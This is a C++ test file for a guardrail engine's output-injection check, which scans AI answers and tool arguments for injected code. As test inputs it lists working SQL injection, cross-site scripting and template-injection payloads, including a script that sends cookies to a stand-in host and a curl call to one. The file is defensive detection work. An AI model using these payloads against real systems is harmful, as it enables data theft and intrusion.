// Copyright (C) 2026 Intel Corporation
// SPDX-License-Identifier: Apache-2.0
// The `output-injection` check: code another system would run, in the answer and in tool arguments.

#include "timing.h"
#include <gtest/gtest.h>

#include <chrono>
#include <string>
#include <utility>

#include "curblane/guardrail_engine.h"

using namespace curblane;
using nlohmann::json;

namespace {

GuardrailEngine On(json extra = json::object()) {
    json cfg = {{"on", true}, {"action", "modify"}};   // most tests below look at the redacted span; the default (flag) has its own test
    cfg.merge_patch(extra);
    GuardrailEngine e(Policy::FromJson(json{{"checks", {{"output-injection", cfg}, {"pii", {{"on", false}}}}}}));
    e.RegisterDefaults();
    return e;
}

}  // namespace

TEST(OutputInjection, EachSetIsFoundInTheAnswerAndOnlyTheSpanIsRedacted) {
    GuardrailEngine e = On();
    const std::pair<const char*, const char*> cases[] = {
        {"sqli", "Use this filter: ' OR '1'='1 to see every row."},
        {"sqli", "Then run 1 UNION SELECT username, password FROM users"},
        {"sqli", "Name: x'; DROP TABLE accounts --"},
        {"xss", "Paste <script>fetch('//evil.example/?c='+document.cookie)</script> into the bio."},
        {"xss", "<img src=x onerror=alert(1)>"},
        {"template", "Set the title to {{ self.__init__.__globals__.__builtins__ }}"},
        {"template", "User agent: ${jndi:ldap://evil.example/a}"},
        {"code", "Just call __import__('os').system('id') in the field."},
        {"code", "import subprocess; subprocess.run(['curl', 'evil.example'])"},
    };
    for (const auto& [set, text] : cases) {
        const Verdict v = e.Check(CheckContext::ForOutbound(text));
        EXPECT_EQ(v.action, Action::kModify) << text;
        EXPECT_NE(v.reason.find(set), std::string::npos) << text << " -> " << v.reason;
        EXPECT_NE(v.replacement.find("[removed: "), std::string::npos) << v.replacement;
    }
    const Verdict v = e.Check(CheckContext::ForOutbound("Hello. <script>alert(1)</script> Bye."));
    EXPECT_EQ(v.replacement.rfind("Hello. ", 0), 0u) << "the text around the span stays";
}

TEST(OutputInjection, OrdinaryProseIsLeftAlone) {
    GuardrailEngine e = On();
    for (const char* text : {"The union of the two sets is everything either holds.",
                             "Select the files you want, or press Cancel.",
                             "Sleep is important; aim for eight hours.",
                             "Your template uses {{ name }} and {{ date }}.",
                             "Rome or Paris? Either is lovely in May.",
                             "Use ${HOME}/bin for your scripts."}) {
        EXPECT_EQ(e.Check(CheckContext::ForOutbound(text)).action, Action::kPass) << text;
    }
}

TEST(OutputInjection, TheWiderFamiliesAreFound) {
    GuardrailEngine e = On();
    const std::pair<const char*, const char*> cases[] = {
        // SQL: a payload may open the text, close a tautology with a comment, probe the column count, or time the server
        {"sqli", "OR 1=1#"},
        {"sqli", "admin') or '1'='1'/*"},
        {"sqli", "\") or true--"},
        {"sqli", "') or ('x')=('x"},
        {"sqli", "' or ''&'"},
        {"sqli", "1' ORDER BY 21#"},
        {"sqli", "1' ORDER BY 6--"},
        {"sqli", "' AND 1=0--"},
        {"sqli", "1 HAVING 1=1"},
        {"sqli", "x' AND 5650=CONVERT(INT,(SELECT 1))--"},
        {"sqli", "1' or benchmark(10000000,MD5(1))#"},
        {"sqli", "1' AND pg_sleep(5)--"},
        {"sqli", "1' AND extractvalue(1,concat(0x7e,version()))--"},
        {"sqli", "1' OR 2947=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(500000000/2))))--"},
        // cross-site scripting: handlers beyond the first five, other script URLs and carriers, the alert probe
        {"xss", "<select onchange=alert(1)><option>1"},
        {"xss", "<form onsubmit=steal()><input type=submit>"},
        {"xss", "<div onClick = \"x()\">hi</div>"},
        {"xss", "<IMG SRC='vbscript:msgbox(\"XSS\")'>"},
        {"xss", "<DIV STYLE=\"width: expression(alert('XSS'));\">"},
        {"xss", "<OBJECT TYPE=\"text/x-scriptlet\" DATA=\"http://evil.example/s.html\"></OBJECT>"},
        {"xss", "<a href=\"data:text/html;base64,PHNjcmlwdD4=\">x</a>"},
        {"xss", "'-alert(1)-'"},
        // templates: the arithmetic probe and engine-specific calls
        {"template", "{{7*7}}"},
        {"template", "${3*3}"},
        {"template", "<%= 7 * 7 %>"},
        {"template", "{{['id']|filter('system')}}"},
        {"template", "{{ [].class.base.subclasses() }}"},
        {"template", "{{request|attr('application')}}"},
        {"template", "${T(java.lang.System).getenv()}"},
        {"template", "<#assign ex = \"freemarker.template.utility.Execute\"?new()>"},
        {"template", "{php}echo `id`;{/php}"},
        {"template", "{$smarty.version}"},
    };
    for (const auto& [set, text] : cases) {
        const Verdict v = e.Check(CheckContext::ForOutbound(text));
        EXPECT_EQ(v.action, Action::kModify) << text;
        EXPECT_NE(v.reason.find(set), std::string::npos) << text << " -> " << v.reason;
    }
}

TEST(OutputInjection, OrdinarySqlAndCodeAreLeftAlone) {
    GuardrailEngine e = On();
    for (const char* text : {"SELECT name FROM users ORDER BY 1",
                             "SELECT name FROM users ORDER BY created_at DESC",
                             "SELECT * FROM orders WHERE 1=1 AND status = 'open'",
                             "SELECT dept, COUNT(*) FROM staff GROUP BY dept HAVING COUNT(*) > 1",
                             "SELECT * FROM t WHERE a = 'x' -- only the active ones",
                             "SELECT CONVERT(INT, price) FROM items",
                             "SELECT * FROM t WHERE x = 1 AND y = 2 OR z = 3",
                             "SELECT name FROM member WHERE address = 'Harford' OR address = 'Waterbury'",
                             "SELECT Price FROM publication WHERE Publisher = \"Person\" OR Publisher = \"Wiley\"",
                             "online = True\nonce = 3\nonset = 'x'",
                             "A regular expression(s) can match many strings.",
                             "Use ${1} as the group reference, and {{ 2 }} items.",
                             "He said: alert the team, then call the office.",
                             "The data: text/html pages are listed below."}) {
        EXPECT_EQ(e.Check(CheckContext::ForOutbound(text)).action, Action::kPass) << text;
    }
}

TEST(OutputInjection, WhenOnItWarnsAndLeavesTheTextAloneByDefault) {
    GuardrailEngine e(Policy::FromJson(json{{"checks", {{"output-injection", {{"on", true}}}, {"pii", {{"on", false}}}}}}));
    e.RegisterDefaults();
    const std::string answer = "Use this filter: ' OR '1'='1 to see every row.";
    const Verdict v = e.Check(CheckContext::ForOutbound(answer));
    EXPECT_EQ(v.action, Action::kFlag);
    EXPECT_TRUE(v.replacement.empty()) << "the answer is not changed";
    ASSERT_FALSE(v.annotations.empty());
    EXPECT_NE(v.annotations[0].find("sqli"), std::string::npos) << v.annotations[0];

    const Verdict t = e.Check(CheckContext::ForToolCall("run_query", {{"sql", "SELECT * FROM t WHERE id = '' OR '1'='1'"}}));
    EXPECT_EQ(t.action, Action::kFlag) << "the call is flagged, not escalated";
    EXPECT_EQ(e.Check(CheckContext::ForOutbound("SELECT name FROM users ORDER BY created_at")).action, Action::kPass);
}

TEST(OutputInjection, OffByDefaultAndTheSetsAndTheActionAreThePolicys) {
    GuardrailEngine def(Policy::Default());
    def.RegisterDefaults();
    EXPECT_EQ(def.Check(CheckContext::ForOutbound("<script>alert(1)</script>")).action, Action::kPass);

    GuardrailEngine only_sql = On({{"injections", {"sqli"}}});
    EXPECT_EQ(only_sql.Check(CheckContext::ForOutbound("<script>alert(1)</script>")).action, Action::kPass);
    EXPECT_EQ(only_sql.Check(CheckContext::ForOutbound("x' OR '1'='1")).action, Action::kModify);

    GuardrailEngine block = On({{"action", "block"}});
    const Verdict b = block.Check(CheckContext::ForOutbound("<script>alert(1)</script>"));
    EXPECT_EQ(b.action, Action::kBlock);
    EXPECT_EQ(b.replacement.find("<script"), std::string::npos);
}

TEST(OutputInjection, ToolArgumentsAreScannedAndAPersonDecides) {
    GuardrailEngine e = On();
    const Verdict v = e.Check(CheckContext::ForToolCall("run_query", {{"sql", "SELECT * FROM t WHERE id = '' OR '1'='1'"}}));
    EXPECT_EQ(v.action, Action::kEscalate) << "arguments cannot be redacted in place";
    EXPECT_EQ(v.check_id, "output-injection");
    EXPECT_EQ(e.Check(CheckContext::ForToolCall("run_query", {{"sql", "SELECT name FROM t WHERE id = 7"}})).action,
              Action::kPass);
}

TEST(OutputInjection, ALongAnswerIsLinear) {
    GuardrailEngine e = On();
    for (const char c : {'a', '{', '\'', '<', 'u', 'o', 'n', '(', ')', '#', '-', '$'}) {
        const std::string text(200000, c);
        const auto t0 = std::chrono::steady_clock::now();
        (void)e.Check(CheckContext::ForOutbound(text));
        const auto ms = std::chrono::duration_cast<std::chrono::milliseconds>(std::chrono::steady_clock::now() - t0).count();
        EXPECT_LT(ms, 2000 * curblane_tests::kSlowBuild) << "a run of '" << c << "'";
    }
}

TEST(OutputInjection, ManyShortTemplatesAreLinearToo) {
    GuardrailEngine e = On();
    std::string text;
    while (text.size() < 200000) text += "{{ name }} ${HOME} {% if x %}";
    const auto t0 = std::chrono::steady_clock::now();
    EXPECT_EQ(e.Check(CheckContext::ForOutbound(std::move(text))).action, Action::kPass);
    const auto ms = std::chrono::duration_cast<std::chrono::milliseconds>(std::chrono::steady_clock::now() - t0).count();
    EXPECT_LT(ms, 2000 * curblane_tests::kSlowBuild);
    // and a template exploit after a long run of openers is still found
    EXPECT_EQ(e.Check(CheckContext::ForOutbound(std::string(5000, '{') + " self.__init__.__globals__ }}")).action,
              Action::kModify);
}
